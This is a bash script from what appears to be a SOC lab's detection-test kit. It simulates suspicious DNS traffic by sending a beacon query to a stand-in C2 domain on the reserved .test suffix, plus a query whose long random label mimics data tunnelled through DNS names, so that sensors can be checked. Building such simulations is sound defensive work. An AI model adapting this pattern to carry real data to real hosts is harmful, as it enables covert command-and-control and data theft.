#!/usr/bin/env bash
# ATK-011  Suspicious DNS: indicator domain and very long labels  (T1071.004, T1572)
#
# Host: Linux endpoint.   Usage: sudo ./atk-011-suspicious-dns.sh run|cleanup
# Prerequisites: dig (bind9-dnsutils). Queries go to the simulated server, which does
# not answer DNS: the query itself is what the sensor records. The domain uses the
# reserved ".test" suffix and never resolves.
SCENARIO=ATK-011
# shellcheck source=lib.sh
. "$(dirname "$0")/lib.sh"

query() { dig +time=1 +tries=1 "@$SIM_SERVER_IP" "$1" A >/dev/null 2>&1 || true; }

do_run() {
  command -v dig >/dev/null || die "install dig first: sudo apt-get install bind9-dnsutils"
  add_sim_route
  query "beacon.soclab-c2.test"
  # A 48-character label, the shape of data encoded into DNS names. It uses a second
  # domain on purpose: one record raises one rule, so on the indicator domain the
  # higher-level indicator rule would win and the long-label rule would never be seen.
  local label
  label="$(head -c 64 /dev/urandom | base64 | tr -d '/+=\n' | head -c 48)"
  query "$label.tunnel.soclab.test"
  log "sent two DNS queries"
}

do_cleanup() { del_sim_route; log "removed the simulation route"; }

main "$@"
